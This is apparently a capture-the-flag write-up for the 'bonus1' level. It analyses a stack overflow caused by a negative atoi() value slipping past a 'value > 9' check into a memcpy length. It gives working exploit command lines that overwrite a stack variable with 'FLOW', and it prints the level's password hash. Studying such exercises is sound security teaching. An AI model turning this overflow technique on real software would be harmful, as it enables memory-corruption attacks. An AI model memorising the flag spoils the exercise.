# Intro

This document analyzes the vulnerability present in the `bonus1` executable.

The program accepts two command-line arguments. The first argument is converted into an integer using `atoi()`, while the second argument is copied into a stack buffer using `memcpy()`. A logic error in the input validation allows unexpected values to reach the copy operation, resulting in a stack-based memory corruption vulnerability.

The objective of this level is to understand how signed integer handling can undermine an otherwise reasonable bounds check and create a dangerous memory-copy condition.

---

# Vulnerability Analysis

The `bonus1` binary contains a memory corruption vulnerability caused by a combination of:

* Insufficient input validation
* Signed integer arithmetic
* Implicit signed-to-unsigned conversion
* Copying user-controlled data into a fixed-size stack buffer

The application attempts to limit the amount of copied data by rejecting values larger than nine. However, negative values are still accepted and later participate in a size calculation passed directly to `memcpy()`.

This creates a dangerous mismatch between the programmer's expectations and how the C runtime interprets the resulting value.

---

# Type of Vulnerability

## Integer Handling Error Leading to Stack-Based Buffer Overflow

The vulnerability is caused by improper validation of a signed integer that is later used as a memory-copy length.

The developer intended to restrict the maximum copy size:

```c
if (value > 9)
    return 1;
```

However, this only blocks values greater than nine.

Negative values remain valid:

```text
-1 <= 9
-2 <= 9
-3 <= 9
```

When the value is later multiplied and passed into `memcpy()`, the signed integer is converted into an unsigned `size_t`, producing an unexpectedly large copy length.

---

# Step by Step Analysis

## Step 0 - Execute the Binary

Start the binary normally:

```bash
./bonus1 1 test
```

The program accepts two arguments and exits normally.

---

## Step 1 - Analyze the Main Function

Disassemble the executable:

Inspect the main function:

```bash
objdump -d bonus1 | sed -n '/<main>:/,/^$/p'
```

Relevant instructions:

```asm
8048438: e8 23 ff ff ff        call   atoi
8048441: 83 7c 24 3c 09        cmpl   $0x9,0x3c(%esp)
8048446: 7e 07                 jle    804844f
```

Equivalent logic:

```c
value = atoi(argv[1]);

if (value > 9)
    return 1;
```

### Result

The program only verifies that the value is not larger than nine.

There is no validation for negative numbers.

---

## Step 2 - Identify the Copy Operation

Further down in the function:

```asm
8048453: lea    0x0(,%eax,4),%ecx
...
8048473: call   memcpy
```

Equivalent logic:

```c
memcpy(buffer, argv[2], value * 4);
```

The integer value directly controls the copy length.

### Result

User input influences the amount of data copied into the stack buffer.

---

## Step 3 - Analyze the Stack Layout

The stack frame is allocated here:

```asm
804842a: sub $0x40,%esp
```

Total local storage:

```text
0x40 = 64 bytes
```

The destination buffer starts at:

```asm
8048464: lea 0x14(%esp),%eax
```

The integer variable is stored at:

```asm
804843d: mov %eax,0x3c(%esp)
```

### Memory Layout

```text
Higher Addresses
│
│ ESP+0x3c  value
│
│ ESP+0x14  buffer
│
│ ESP+0x00
│
Lower Addresses
```

Calculating the distance:

```text
0x3c - 0x14 = 0x28
```

```text
0x28 = 40 bytes
```

### Result

The integer variable resides directly above the buffer in the stack frame.

---

## Step 4 - Understanding the Logic Error

Consider a negative input:

```text
value = -1
```

The bounds check succeeds:

```c
if (-1 > 9)
```

which evaluates to:

```text
false
```

Execution therefore reaches:

```c
memcpy(buffer, argv[2], value * 4);
```

### Arithmetic

```text
-1 * 4 = -4
```

However, `memcpy()` expects:

```c
size_t length
```

which is an unsigned type.

The value is therefore interpreted differently:

```text
-4 -> 0xFFFFFFFC
```

On a 32-bit system:

```text
4294967292 bytes
```

### Result

The program attempts to copy an enormous amount of data into a small stack buffer, resulting in memory corruption and usually a segmentation fault.

---

## Step 5 - Identify the Program Goal

Later in the function:

```asm
8048478: cmpl $0x574f4c46,0x3c(%esp)
```

The program compares the integer variable against a magic value:

```c
if (value == 0x574F4C46)
{
    execl(...);
}
```

The constant:

```text
0x574F4C46
```

corresponds to:

```text
"FLOW"
```

when viewed as bytes in memory on a little-endian architecture.

### Result

The variable checked by the program is stored immediately adjacent to the stack buffer.

This makes the stack layout security-sensitive.

---

## Step 5 – The Payload Construction

We need to pass the first check with a number less than 9. This value later also needs to copy more than `value * 4` bytes to the stack and as we know we need more than 40 we need make use of the signed/unsigned overflow behavior. With using a negative number here we satisfy the first codition and still have a value big enough for our overwrite of `buffer` and `value` together. It just should not be so big that it causes a segmentation fault.

From our stack layout we already know, that we want to fill the `buffer` variable with `40 bytes` and then overwrite the `value` variable memory with the equivalent for `0x574f4c46` what would be `"\x46\x4c\x4f\x57"` in little endian or as string the word `FLOW`.



```bash
./bonus1 $(python -c 'print("-2147483608")') $(python -c 'print("A"*40 + "\x46\x4c\x4f\x57")')
```

or

```bash
./bonus1 $(python -c 'print("-2147483608")') $(python -c 'print("A"*40 + "FLOW")')
```

## Pass

```text
579bd19263eb8655e4cf7b742d75edf8c38226925d78db8163506f5191825245
```

### Result

The integer variable is positioned immediately after the buffer.

This relationship is the key observation revealed through static analysis.

---

# Why This Vulnerability Exists

The bug originates from an incorrect assumption:

```c
if (value > 9)
```

was intended to guarantee a safe copy length.

However, the code fails to account for negative values and for the implicit conversion performed when passing a signed integer to an unsigned memory-size parameter.

The combination of these two issues creates the vulnerability.

---

# Summary Cheat Sheet

| Component | Purpose |
|------------|------------|
| `atoi()` | Converts user input into a signed integer |
| `value > 9` | Intended bounds check |
| `value * 4` | Determines copy length |
| `memcpy()` | Copies user data into stack buffer |
| Buffer | Located at `ESP + 0x14` |
| Value | Located at `ESP + 0x3c` |
| Distance | 40 bytes |
| Root Cause | Signed-to-unsigned conversion |

---

# Why This Works

The vulnerability exists because the application validates only the upper bound of a signed integer. Negative values successfully bypass the check and participate in a later memory-size calculation. When the resulting negative value is interpreted as an unsigned `size_t`, it becomes an unexpectedly large positive number. This causes `memcpy()` to operate outside the intended buffer boundaries, corrupting stack memory and violating the assumptions made by the program's control-flow logic.

---

# Lessons Learned

* Always validate both lower and upper bounds.
* Never use untrusted input directly as a memory-copy length.
* Be aware of implicit signed-to-unsigned conversions.
* Small arithmetic mistakes can lead to severe memory corruption vulnerabilities.
* Understanding stack layout is essential for secure software development.